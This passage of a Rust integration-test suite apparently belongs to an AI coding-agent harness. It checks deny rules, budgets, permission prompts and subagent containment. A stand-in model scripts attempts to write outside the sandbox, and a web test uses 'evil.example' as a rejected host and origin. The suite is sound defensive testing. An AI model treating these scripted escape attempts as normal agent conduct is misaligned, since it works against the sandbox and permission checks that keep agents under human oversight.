        _ => sse(&[json!({"type": "text", "text": "done"})], "end_turn"),
    });
    let (_root, home, work) = setup(port);
    let cfg = home.join("config.toml");
    let text = std::fs::read_to_string(&cfg).unwrap();
    std::fs::write(&cfg, format!("{text}{rules}")).unwrap();
    std::fs::create_dir_all(home.join("agents")).unwrap();
    std::fs::write(home.join("agents/reviewer.md"), definition).unwrap();
    let out = prima(&home, &work, "review it");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let seen = seen.lock().unwrap();
    assert_eq!(seen.len(), 2, "no subagent ran");
    seen.last().unwrap().body["messages"].to_string()
}

#[test]
fn a_deny_rule_for_subagents_holds_for_named_ones() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let last = refused_named_agent("[rules]\ndeny = [\"prima -p *\"]\n", "Review.\n");
    assert!(last.contains("blocked by the deny rule `prima -p *`"), "{last}");
}

#[test]
fn a_definitions_budget_applies_without_a_session_budget() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let last = refused_named_agent("", "---\nmax_cost_usd: 0\n---\nReview.\n");
    assert!(last.contains("the budget for a subagent is spent"), "{last}");
}

#[test]
fn a_fork_goes_on_in_a_copy_and_continue_skips_subagent_sessions() {
    let (port, _seen) = serve(|body, _| {
        let n = body["messages"].as_array().unwrap().len();
        sse(&[json!({"type": "text", "text": format!("reply to {n}")})], "end_turn")
    });
    let (_root, home, work) = setup(port);
    let run = |args: &[&str]| {
        Command::new(env!("CARGO_BIN_EXE_prima"))
            .args(args)
            .current_dir(&work)
            .env("PRIMA_HOME", &home)
            .env("ANTHROPIC_API_KEY", "sk-test-key")
            .output()
            .unwrap()
    };
    assert!(run(&["-p", "first message"]).status.success());
    let sessions = || -> Vec<std::path::PathBuf> { std::fs::read_dir(home.join("sessions")).unwrap().flatten().map(|e| e.path()).collect() };
    let original = sessions()[0].clone();
    let out = run(&["-c", "--fork", "-p", "second message"]);
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let all = sessions();
    assert_eq!(all.len(), 2);
    let fork = all.iter().find(|p| **p != original).unwrap();
    let t = |p: &std::path::Path| std::fs::read_to_string(p.join("context/transcript.json")).unwrap();
    assert!(t(fork).contains("first message") && t(fork).contains("second message"));
    assert!(!t(&original).contains("second message"), "the original stays as it was");
    assert!(!run(&["--fork", "-p", "x"]).status.success(), "--fork needs a session to copy");
}

#[test]
fn several_tasks_start_subagents_in_parallel_each_judged_alone() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let (port, seen) = serve(move |body, _| {
        let first = body["messages"][0].to_string();
        for t in ["task A", "task B"] {
            if first.contains(t) && !first.contains("both") {
                return sse(&[json!({"type": "text", "text": format!("did {t}")})], "end_turn");
            }
        }
        match body["messages"].to_string().matches("tool_result").count() {
            0 => sse(&[json!({"type": "tool_use", "id": "p1", "input": {"command": format!("{exe} -p 'task A' -p 'task B'")}})], "tool_use"),
            _ => sse(&[json!({"type": "text", "text": "both done"})], "end_turn"),
        }
    });
    let (_root, home, work) = setup(port);
    let out = prima(&home, &work, "do both tasks with subagents");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let seen = seen.lock().unwrap();
    let last = seen.last().unwrap().body["messages"].to_string();
    assert!(last.contains("=== subagent 1 of 2 (done) ===\\ndid task A") && last.contains("=== subagent 2 of 2 (done) ===\\ndid task B"), "{last}");
    let sessions: Vec<_> = std::fs::read_dir(home.join("sessions")).unwrap().flatten().map(|e| e.path()).collect();
    assert_eq!(sessions.len(), 3);
    let ledgers: String = sessions.iter().map(|s| std::fs::read_to_string(s.join("state/ledger.jsonl")).unwrap()).collect();
    assert!(ledgers.contains("prima -p \\\"task A\\\"") && ledgers.contains("prima -p \\\"task B\\\""), "{ledgers}");
    // Outside a command there is nothing to run them in parallel.
    let out = Command::new(env!("CARGO_BIN_EXE_prima")).args(["-p", "a", "-p", "b"]).env("PRIMA_HOME", &home).output().unwrap();
    assert!(!out.status.success() && String::from_utf8_lossy(&out.stderr).contains("only inside a command"));
}

#[test]
fn a_deny_rule_stops_one_parallel_task_and_not_the_other() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let (port, seen) = serve(move |body, _| {
        let first = body["messages"][0].to_string();
        if first.contains("task A") && !first.contains("both") {
            return sse(&[json!({"type": "text", "text": "did task A"})], "end_turn");
        }
        match body["messages"].to_string().matches("tool_result").count() {
            0 => sse(&[json!({"type": "tool_use", "id": "p1", "input": {"command": format!("{exe} -p 'task A' -p 'task B'")}})], "tool_use"),
            _ => sse(&[json!({"type": "text", "text": "both done"})], "end_turn"),
        }
    });
    let (_root, home, work) = setup(port);
    let cfg = home.join("config.toml");
    let text = std::fs::read_to_string(&cfg).unwrap();
    std::fs::write(&cfg, format!("{text}[rules]\ndeny = [\"prima -p *task B*\"]\n")).unwrap();
    let out = prima(&home, &work, "do both tasks with subagents");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let last = seen.lock().unwrap().last().unwrap().body["messages"].to_string();
    assert!(last.contains("=== subagent 1 of 2 (done) ===\\ndid task A"), "{last}");
    assert!(last.contains("=== subagent 2 of 2 (refused) ===\\nblocked by the deny rule"), "{last}");
    assert!(last.contains("[exit 1"), "{last}");
}

/// `prima acp` driven as an editor would: requests in, updates and answers out.
struct Acp {
    child: std::process::Child,
    stdin: std::process::ChildStdin,
    lines: std::sync::mpsc::Receiver<Value>,
    seen: Vec<Value>,
}

impl Acp {
    fn start(home: &std::path::Path, args: &[&str]) -> Self {
        let mut child = Command::new(env!("CARGO_BIN_EXE_prima"))
            .arg("acp")
            .args(args)
            .env("PRIMA_HOME", home)
            .env("ANTHROPIC_API_KEY", "sk-test-key")
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::inherit())
            .spawn()
            .unwrap();
        let stdin = child.stdin.take().unwrap();
        let stdout = child.stdout.take().unwrap();
        let (tx, lines) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            for l in BufReader::new(stdout).lines().map_while(Result::ok) {
                let v: Value = serde_json::from_str(&l).expect("stdout carries only JSON lines");
                if tx.send(v).is_err() {
                    break;
                }
            }
        });
        Self { child, stdin, lines, seen: vec![] }
    }

    fn send(&mut self, v: Value) {
        writeln!(self.stdin, "{v}").unwrap();
    }

    /// Read until a message matches; everything read is kept in `seen`.
    fn until(&mut self, f: impl Fn(&Value) -> bool) -> Value {
        loop {
            let Ok(v) = self.lines.recv_timeout(std::time::Duration::from_secs(30)) else {
                panic!("no message within 30s; so far: {:#?}", self.seen);
            };
            self.seen.push(v.clone());
            if f(&v) {
                return v;
            }
        }
    }

    fn call(&mut self, id: u64, method: &str, params: Value) -> Value {
        self.send(json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params}));
        self.until(|v| v["id"] == id && v.get("method").is_none())
    }
}

impl Drop for Acp {
    fn drop(&mut self) {
        let _ = self.child.kill();
    }
}

#[test]
fn an_editor_runs_prima_over_acp() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let (port, _seen) = serve(|body, _| {
        let all = body["messages"].to_string();
        let results = all.matches("tool_result").count();
        if all.contains("outside please") {
            let last = body["messages"].as_array().unwrap().last().unwrap().to_string();
            return if last.contains("outside please") {
                sse(&[json!({"type": "tool_use", "id": "e1", "input": {"command": "echo out > ../outside.txt", "escalate": true}})], "tool_use")
            } else {
                sse(&[json!({"type": "text", "text": "went outside"})], "end_turn")
            };
        }
        match results {
            0 => sse(&[json!({"type": "text", "text": "Writing it."}), json!({"type": "tool_use", "id": "c1", "input": {"command": "echo hi > a.txt"}})], "tool_use"),
            _ => sse(&[json!({"type": "text", "text": "done"})], "end_turn"),
        }
    });
    let (_root, home, work) = setup(port);
    let mut acp = Acp::start(&home, &["--mode", "ask"]);
    let init = acp.call(0, "initialize", json!({"protocolVersion": 1, "clientCapabilities": {}, "clientInfo": {"name": "test", "version": "1"}}));
    assert_eq!(init["result"]["protocolVersion"], 1);
    assert_eq!(init["result"]["agentCapabilities"]["loadSession"], true);
    let new = acp.call(1, "session/new", json!({"cwd": work, "mcpServers": []}));
    let sid = new["result"]["sessionId"].as_str().unwrap().to_string();
    assert_eq!(new["result"]["modes"]["currentModeId"], "ask");

    let r = acp.call(2, "session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "write a.txt"}]}));
    assert_eq!(r["result"]["stopReason"], "end_turn");
    assert_eq!(std::fs::read_to_string(work.join("a.txt")).unwrap(), "hi\n");
    let updates: Vec<&Value> = acp.seen.iter().filter(|v| v["method"] == "session/update").map(|v| &v["params"]["update"]).collect();
    assert!(updates.iter().any(|u| u["sessionUpdate"] == "agent_message_chunk" && u["content"]["text"] == "Writing it."));
    assert!(updates.iter().any(|u| u["sessionUpdate"] == "tool_call" && u["toolCallId"] == "c1" && u["kind"] == "execute"));
    assert!(updates.iter().any(|u| u["sessionUpdate"] == "tool_call_update" && u["toolCallId"] == "c1" && u["status"] == "completed"));

    // In ask mode, a command outside the sandbox is the editor's permission prompt.
    acp.send(json!({"jsonrpc": "2.0", "id": 3, "method": "session/prompt", "params": {"sessionId": sid, "prompt": [{"type": "text", "text": "outside please"}]}}));
    let ask = acp.until(|v| v["method"] == "session/request_permission");
    assert_eq!(ask["params"]["toolCall"]["toolCallId"], "e1");
    let allow = ask["params"]["options"].as_array().unwrap().iter().find(|o| o["kind"] == "allow_once").unwrap()["optionId"].clone();
    acp.send(json!({"jsonrpc": "2.0", "id": ask["id"], "result": {"outcome": {"outcome": "selected", "optionId": allow}}}));
    let r = acp.until(|v| v["id"] == 3 && v.get("method").is_none());
    assert_eq!(r["result"]["stopReason"], "end_turn");
    assert!(work.parent().unwrap().join("outside.txt").exists());
    // A cancelled prompt is a refusal, not an approval.
    std::fs::remove_file(work.parent().unwrap().join("outside.txt")).unwrap();
    acp.send(json!({"jsonrpc": "2.0", "id": 4, "method": "session/prompt", "params": {"sessionId": sid, "prompt": [{"type": "text", "text": "outside please"}]}}));
    let ask = acp.until(|v| v["method"] == "session/request_permission");
    acp.send(json!({"jsonrpc": "2.0", "id": ask["id"], "result": {"outcome": {"outcome": "cancelled"}}}));
    acp.until(|v| v["id"] == 4 && v.get("method").is_none());
    assert!(!work.parent().unwrap().join("outside.txt").exists());

    // Loading it again replays the conversation.
    drop(acp);
    let mut acp = Acp::start(&home, &[]);
    acp.call(0, "initialize", json!({"protocolVersion": 1, "clientCapabilities": {}}));
    let r = acp.call(1, "session/load", json!({"sessionId": sid, "cwd": work, "mcpServers": []}));
    assert!(r.get("error").is_none(), "{r}");
    let replayed: Vec<&Value> = acp.seen.iter().filter(|v| v["method"] == "session/update").map(|v| &v["params"]["update"]).collect();
    assert!(replayed.iter().any(|u| u["sessionUpdate"] == "user_message_chunk" && u["content"]["text"] == "write a.txt"), "{replayed:?}");
    assert!(replayed.iter().any(|u| u["sessionUpdate"] == "tool_call" && u["toolCallId"] == "c1" && u["status"] == "completed"), "{replayed:?}");
    // How each command went is replayed too: the one the editor refused shows as not run.
    assert!(
        replayed.iter().any(|u| u["sessionUpdate"] == "tool_call" && u["status"] == "failed"
            && u["content"][0]["content"]["text"].as_str().is_some_and(|t| t.starts_with("Not run"))),
        "{replayed:?}"
    );
    let err = acp.call(2, "nonsense/method", json!({}));
    assert_eq!(err["error"]["code"], -32601);
}

#[test]
fn the_web_page_speaks_acp_behind_its_token() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let (port, _seen) = serve(|body, _| match body["messages"].to_string().matches("tool_result").count() {
        0 => sse(&[json!({"type": "tool_use", "id": "w1", "input": {"command": "echo web > w.txt"}})], "tool_use"),
        _ => sse(&[json!({"type": "text", "text": "from the web"})], "end_turn"),
    });
    let (_root, home, work) = setup(port);
    let mut child = Command::new(env!("CARGO_BIN_EXE_prima"))
        .args(["web", "--port", "0"])
        .current_dir(&work)
        .env("PRIMA_HOME", &home)
        .env("ANTHROPIC_API_KEY", "sk-test-key")
        .stderr(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let mut err = BufReader::new(child.stderr.take().unwrap());
    let mut first = String::new();
    err.read_line(&mut first).unwrap();
    let url = first.trim().strip_prefix("prima web: ").unwrap().to_string();
    let rest = url.strip_prefix("http://").unwrap();
    let (addr, query) = rest.split_once("/?t=").unwrap();
    let token = query.to_string();
    let http = |req: String| -> String {
        let mut s = std::net::TcpStream::connect(addr).unwrap();
        s.write_all(req.as_bytes()).unwrap();
        let mut out = String::new();
        s.read_to_string(&mut out).unwrap();
        out
    };
    assert!(http(format!("GET / HTTP/1.1\r\nHost: {addr}\r\n\r\n")).starts_with("HTTP/1.1 403"), "no token");
    assert!(http(format!("GET /?t={token} HTTP/1.1\r\nHost: evil.example\r\n\r\n")).starts_with("HTTP/1.1 403"), "another host");
    let page = http(format!("GET /?t={token} HTTP/1.1\r\nHost: {addr}\r\n\r\n"));
    assert!(page.starts_with("HTTP/1.1 200") && page.contains("<title>prima</title>") && page.contains(&token));
    let rpc = |v: Value, origin: &str| {
        let body = v.to_string();
        http(format!(
            "POST /rpc HTTP/1.1\r\nHost: {addr}\r\nOrigin: {origin}\r\nX-Prima-Token: {token}\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        ))
    };
    assert!(rpc(json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}}), "https://evil.example").starts_with("HTTP/1.1 403"));
    // The event stream first, then the requests; their answers come back on it.
    let mut events = std::net::TcpStream::connect(addr).unwrap();
    events.write_all(format!("GET /events?t={token} HTTP/1.1\r\nHost: {addr}\r\n\r\n").as_bytes()).unwrap();
    let mut events = BufReader::new(events);
    let mut line = String::new();
    while !line.starts_with(": open") {
        line.clear();
        events.read_line(&mut line).unwrap();
    }
    let origin = format!("http://{addr}");
    let mut next = |want: &dyn Fn(&Value) -> bool| -> Value {
        loop {
            let mut l = String::new();
            events.read_line(&mut l).unwrap();
            if let Some(d) = l.strip_prefix("data: ") {
                let v: Value = serde_json::from_str(d.trim()).unwrap();
                if want(&v) {
                    return v;
                }
            }
        }
    };
    assert!(rpc(json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": 1}}), &origin).starts_with("HTTP/1.1 204"));
    assert_eq!(next(&|v| v["id"] == 1)["result"]["protocolVersion"], 1);
    rpc(json!({"jsonrpc": "2.0", "id": 2, "method": "session/new", "params": {"cwd": work, "mcpServers": []}}), &origin);
    let sid = next(&|v| v["id"] == 2)["result"]["sessionId"].as_str().unwrap().to_string();
    rpc(json!({"jsonrpc": "2.0", "id": 3, "method": "session/prompt", "params": {"sessionId": sid, "prompt": [{"type": "text", "text": "go"}]}}), &origin);
    let chunk = next(&|v| v["params"]["update"]["sessionUpdate"] == "agent_message_chunk");
    assert_eq!(chunk["params"]["update"]["content"]["text"], "from the web");
    assert_eq!(next(&|v| v["id"] == 3)["result"]["stopReason"], "end_turn");
    assert_eq!(std::fs::read_to_string(work.join("w.txt")).unwrap(), "web\n");
    rpc(json!({"jsonrpc": "2.0", "id": 4, "method": "_prima/sessions", "params": {}}), &origin);
    assert_eq!(next(&|v| v["id"] == 4)["result"]["sessions"][0]["sessionId"], sid.as_str());
    let _ = child.kill();
    let _ = child.wait();
}

/// A stand-in model for background subagents: the parent runs *parent_cmds* one per turn step, then replies; a
/// subagent (its first message holds "JOB:") runs what its latest instruction names.
fn background_api(parent_cmds: Vec<String>) -> (u16, Arc<Mutex<Vec<Recorded>>>) {
    background_api_hooked(parent_cmds, |_| {})
}

/// The same, with *hook* seeing each request before it is answered.
fn background_api_hooked(parent_cmds: Vec<String>, hook: impl Fn(&Value) + Send + 'static) -> (u16, Arc<Mutex<Vec<Recorded>>>) {
    serve(move |body, _| {
        hook(body);
        let msgs = body["messages"].as_array().unwrap();
        let first = msgs[0].to_string();
        let last = msgs.last().unwrap().to_string();
        let calls = body["messages"].to_string().matches("\"tool_use\"").count();
        if first.contains("JOB:") {
            // `OUT` asks once to run something outside the sandbox.
            if last.contains("JOB: OUT") && !last.contains("tool_result") {
                return sse(&[json!({"type": "tool_use", "id": format!("o{calls}"), "input": {"command": "echo out > ../child-out.txt", "escalate": true}})], "tool_use");
            }
            // A subagent: `SLOW` runs a slow command once; otherwise it answers what it was last told.
            if last.contains("SLOW") && !last.contains("tool_result") {
                return sse(&[json!({"type": "tool_use", "id": format!("s{calls}"), "input": {"command": "sleep 4; touch late-sub.txt"}})], "tool_use");
            }
            let said = if last.contains("now more") { "did more" } else { "job done" };
            return sse(&[json!({"type": "text", "text": said})], "end_turn");
        }
        match parent_cmds.get(calls) {
            Some(c) if !last.contains("Subagent a1") || calls == 0 => {
                sse(&[json!({"type": "tool_use", "id": format!("p{calls}"), "input": {"command": c, "timeout_s": 60}})], "tool_use")
            }
            _ => sse(&[json!({"type": "text", "text": format!("parent done after {calls} commands")})], "end_turn"),
        }
    })
}

fn ledgers(home: &std::path::Path) -> Vec<String> {
    std::fs::read_dir(home.join("sessions")).unwrap().flatten().map(|s| std::fs::read_to_string(s.path().join("state/ledger.jsonl")).unwrap_or_default()).collect()
}

#[test]
fn a_background_subagent_reports_and_takes_more_instructions() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let cmds = vec![
        format!("{exe} agent start 'JOB: count things'"),
        format!("{exe} agent wait a1"),
        format!("{exe} agent send a1 'now more'; {exe} agent wait a1; {exe} agent list"),
    ];
    let (port, seen) = background_api(cmds);
    let (_root, home, work) = setup(port);
    let out = prima(&home, &work, "use a background subagent");
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(out.status.success(), "{stderr}");
    let seen = seen.lock().unwrap();
    let parent: Vec<String> = seen.iter().filter(|r| !r.body["messages"][0].to_string().contains("JOB:")).map(|r| r.body["messages"].to_string()).collect();
    let all = parent.last().unwrap();
    assert!(all.contains("started a1"), "{all}");
    assert!(all.contains("=== a1 (idle) ===\\njob done"), "{all}");
    assert!(all.contains("did more") && all.contains("a1 - [idle]"), "{all}");
    // The subagent's record: the person's message as theirs, both instructions as the parent agent's.
    let l = ledgers(&home);
    let child = l.iter().find(|x| x.contains("JOB: count things") && x.contains("\"delegated\"")).expect("a subagent ledger");
    assert!(child.matches("\"kind\":\"delegated\"").count() >= 2 && child.contains("now more"), "{child}");
    assert!(!child.contains("\"kind\":\"user\",\"text\":\"now more\""), "an instruction from the agent is not the person's");
    let parent_ledger = l.iter().find(|x| x.contains("use a background subagent") && !x.contains("\"delegated\"")).unwrap();
    assert!(!parent_ledger.contains("job done"), "a report is never the person's words");
}

/// An idle subagent falls asleep (its process ends), and a message wakes it in a new process that loads its
/// conversation.
#[test]
fn an_idle_subagent_falls_asleep_and_wakes_with_its_conversation() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let cmds = vec![
        format!("{exe} agent start 'JOB: count things'"),
        format!("{exe} agent wait a1; sleep 3; {exe} agent list"),
        format!("{exe} agent send a1 'now more'; {exe} agent wait a1; {exe} agent list"),
    ];
    // While it is asleep (when the parent has listed it so, before the next command), it has no process.
    let pid: Arc<Mutex<Option<u32>>> = Default::default();
    let asleep_children: Arc<Mutex<Option<String>>> = Default::default();
    let (p2, a2) = (pid.clone(), asleep_children.clone());
    let (port, seen) = background_api_hooked(cmds, move |body| {
        let all = body["messages"].to_string();
        if all.contains("a1 - [asleep]") && !all.contains("now more") && a2.lock().unwrap().is_none() {
            let parent = p2.lock().unwrap().unwrap().to_string();
            let ps = Command::new("pgrep").args(["-P", &parent, "-f", "acp"]).output().unwrap();
            *a2.lock().unwrap() = Some(String::from_utf8_lossy(&ps.stdout).trim().to_string());
        }
    });
    let (_root, home, work) = setup(port);
    let cfg = home.join("config.toml");
    let text = std::fs::read_to_string(&cfg).unwrap();
    std::fs::write(&cfg, format!("{text}\n[subagents]\nsleep_after_s = 1\n")).unwrap();
    let run = Command::new(env!("CARGO_BIN_EXE_prima"))
        .args(["-p", "use a background subagent"])
        .current_dir(&work)
        .env("PRIMA_HOME", &home)
        .env("ANTHROPIC_API_KEY", "sk-test-key")
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    *pid.lock().unwrap() = Some(run.id());
    let out = run.wait_with_output().unwrap();
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    assert_eq!(asleep_children.lock().unwrap().as_deref(), Some(""), "no `prima acp` process while it sleeps");
    let seen = seen.lock().unwrap();
    let parent = seen.iter().rev().find(|r| !r.body["messages"][0].to_string().contains("JOB:")).unwrap().body["messages"].to_string();
    assert!(parent.contains("a1 - [asleep]"), "{parent}");
    assert!(parent.contains("did more") && parent.contains("a1 - [idle]"), "{parent}");
    // Woken with what it had said before.
    let woke = seen.iter().find(|r| r.body["messages"].to_string().contains("now more")).unwrap().body["messages"].to_string();
    assert!(woke.contains("JOB: count things") && woke.contains("job done"), "{woke}");
}

#[test]
fn a_headless_parent_waits_for_its_subagent_and_goes_on_with_the_report() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let (port, seen) = background_api(vec![format!("{exe} agent start 'JOB: background'")]);
    let (_root, home, work) = setup(port);
    let out = prima(&home, &work, "start one and finish");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let seen = seen.lock().unwrap();
    let last = seen.iter().rev().find(|r| !r.body["messages"][0].to_string().contains("JOB:")).unwrap().body["messages"].to_string();
    assert!(last.contains("[harness] Subagent a1 finished") && last.contains("job done"), "{last}");
}

#[test]
fn pausing_stops_a_subagents_command_and_deny_rules_hold_for_agent_commands() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let cmds = vec![format!("{exe} agent start 'JOB: SLOW'; sleep 2; {exe} agent pause a1; sleep 1; {exe} agent list")];
    let (port, seen) = background_api(cmds);
    let (_root, home, work) = setup(port);
    let out = prima(&home, &work, "start and pause");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    std::thread::sleep(std::time::Duration::from_secs(4));
    assert!(!work.join("late-sub.txt").exists(), "a paused subagent's command must stop");
    let last = seen.lock().unwrap().iter().rev().find(|r| !r.body["messages"][0].to_string().contains("JOB:")).unwrap().body["messages"].to_string();
    assert!(last.contains("a1 - [paused]"), "{last}");

    // A rule for subagents in general blocks the background forms too.
    let cmds = vec![format!("{exe} agent start 'JOB: x'; echo start=$?")];
    let (port, seen) = background_api(cmds);
    let (_root, home, work) = setup(port);
    let cfg = home.join("config.toml");
    let text = std::fs::read_to_string(&cfg).unwrap();
    // Written for the new form only.
    std::fs::write(&cfg, format!("{text}[rules]\ndeny = [\"prima agent *\"]\n")).unwrap();
    assert!(prima(&home, &work, "try").status.success());
    let last = seen.lock().unwrap().last().unwrap().body["messages"].to_string();
    assert!(last.contains("blocked by the deny rule `prima agent *`") && last.contains("start=1"), "{last}");
}

#[test]
fn a_killed_parent_takes_its_subagents_commands_with_it() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let (port, _seen) = background_api(vec![format!("{exe} agent start 'JOB: SLOW'; sleep 30")]);
    let (_root, home, work) = setup(port);
    let mut parent = Command::new(env!("CARGO_BIN_EXE_prima"))
        .args(["-p", "start one"])
        .current_dir(&work)
        .env("PRIMA_HOME", &home)
        .env("ANTHROPIC_API_KEY", "sk-test-key")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .unwrap();
    std::thread::sleep(std::time::Duration::from_millis(2500));
    // SIGKILL: no clean-up of its own. The subagent sees its stdin close.
    parent.kill().unwrap();
    parent.wait().unwrap();
    std::thread::sleep(std::time::Duration::from_secs(5));
    assert!(!work.join("late-sub.txt").exists(), "the subagent's command must not outlive a killed parent");
}

#[test]
fn a_parents_limits_reach_a_subagent_before_its_next_command() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let (port, _seen) = serve(|body, _| match body["messages"].to_string().matches("tool_result").count() {
        0 => sse(&[json!({"type": "tool_use", "id": "x1", "input": {"command": "echo out > ../escaped.txt", "escalate": true}})], "tool_use"),
        _ => sse(&[json!({"type": "text", "text": "ok"})], "end_turn"),
    });
    let (_root, home, work) = setup(port);
    let parent_ledger = home.join("parent-ledger.jsonl");
    std::fs::write(&parent_ledger, "").unwrap();
    // A subagent process, as the manager starts one (yolo: nothing would stop it but the parent's limits).
    let mut child = Command::new(env!("CARGO_BIN_EXE_prima"))
        .args(["acp", "--mode", "yolo"])
        .env("PRIMA_HOME", &home)
        .env("ANTHROPIC_API_KEY", "sk-test-key")
        .env("PRIMA_PARENT_LEDGER", &parent_ledger)
        .env("PRIMA_PARENT_SESSION", "parent")
        .env("PRIMA_DEPTH", "1")
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut out = BufReader::new(child.stdout.take().unwrap());
    fn answer(out: &mut impl BufRead, id: u64) -> Value {
        loop {
            let mut l = String::new();
            out.read_line(&mut l).unwrap();
            let r: Value = serde_json::from_str(&l).unwrap();
            if r["id"] == id && r.get("method").is_none() {
                return r;
            }
        }
    }
    writeln!(stdin, "{}", json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": 1}})).unwrap();
    answer(&mut out, 1);
    writeln!(stdin, "{}", json!({"jsonrpc": "2.0", "id": 2, "method": "session/new", "params": {"cwd": work, "mcpServers": []}})).unwrap();
    let sid = answer(&mut out, 2)["result"]["sessionId"].as_str().unwrap().to_string();
    // The parent switched to ask with nobody to ask: from now on, nothing outside the sandbox (yolo or not).
    writeln!(stdin, "{}", json!({"jsonrpc": "2.0", "method": "_prima/limits", "params": {"sessionId": sid, "mode": "auto",
        "refuse": "the parent session is in ask mode and nobody can be asked", "paused": false, "person": false}})).unwrap();
    writeln!(stdin, "{}", json!({"jsonrpc": "2.0", "id": 3, "method": "session/prompt", "params": {"sessionId": sid, "prompt": [{"type": "text", "text": "go"}]}})).unwrap();
    let r = answer(&mut out, 3);
    assert_eq!(r["result"]["stopReason"], "end_turn", "{r}");
    assert!(!work.parent().unwrap().join("escaped.txt").exists(), "the parent's refusal reached the subagent");
    // Its record: the prompt is the parent agent's.
    let child_ledger = ledgers(&home).into_iter().find(|l| l.contains("\"delegated\"")).unwrap();
    assert!(child_ledger.contains("nobody can be asked"), "{child_ledger}");
    drop(stdin);
    let _ = child.wait();
}

#[test]
fn background_subagents_started_together_share_the_budget() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let (port, seen) = background_api(vec![format!("{exe} agent start 'JOB: one'; {exe} agent start 'JOB: two'; {exe} agent wait")]);
    let (_root, home, work) = setup(port);
    let out = Command::new(env!("CARGO_BIN_EXE_prima"))
        .args(["--max-cost", "1", "-p", "two at once"])
        .current_dir(&work)
        .env("PRIMA_HOME", &home)
        .env("ANTHROPIC_API_KEY", "sk-test-key")
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let last = seen.lock().unwrap().iter().rev().find(|r| !r.body["messages"][0].to_string().contains("JOB:")).unwrap().body["messages"].to_string();
    assert!(last.contains("started a1") && last.contains("started a2"), "the second must not find the budget spent: {last}");
    assert!(!last.contains("budget for a subagent is spent"), "{last}");
}

/// The ACP v2 schema (agentclientprotocol/agent-client-protocol, schema/v2/schema.json at 4ae1273, 2026-12-15,
/// Apache-2.0): what prima sends on a v2 connection is checked against it, not against prima's own reading of it.
struct Schema(Value);

impl Schema {
    fn load() -> Self {
        Self(serde_json::from_str(include_str!("acp-v2-schema.json")).unwrap())
    }

    /// The draft (unstable) v2 schema of the same repository (schema/v2/schema.unstable.json at 32be409,
    /// 2026-12-16): cursors, fork and rewind.
    fn load_unstable() -> Self {
        Self(serde_json::from_str(include_str!("acp-v2-unstable-schema.json")).unwrap())
    }

    fn check(&self, def: &str, v: &Value, what: &str) {
        let mut s = self.0.clone();
        let o = s.as_object_mut().unwrap();
        o.remove("anyOf");
        o.remove("allOf");
        o.insert("$ref".into(), json!(format!("#/$defs/{def}")));
        let validator = jsonschema::validator_for(&s).unwrap();
        let errors: Vec<String> = validator.iter_errors(v).map(|e| format!("{} at {}", e, e.instance_path)).collect();
        assert!(errors.is_empty(), "{what} is not a valid {def}: {errors:#?}\n{v:#}");
    }

    /// The properties *def* declares, through its allOf/anyOf branches.
    fn props(&self, def: &str) -> std::collections::HashSet<String> {
        let d = &self.0["$defs"][def];
        let mut out: std::collections::HashSet<String> = d["properties"].as_object().map(|o| o.keys().cloned().collect()).unwrap_or_default();
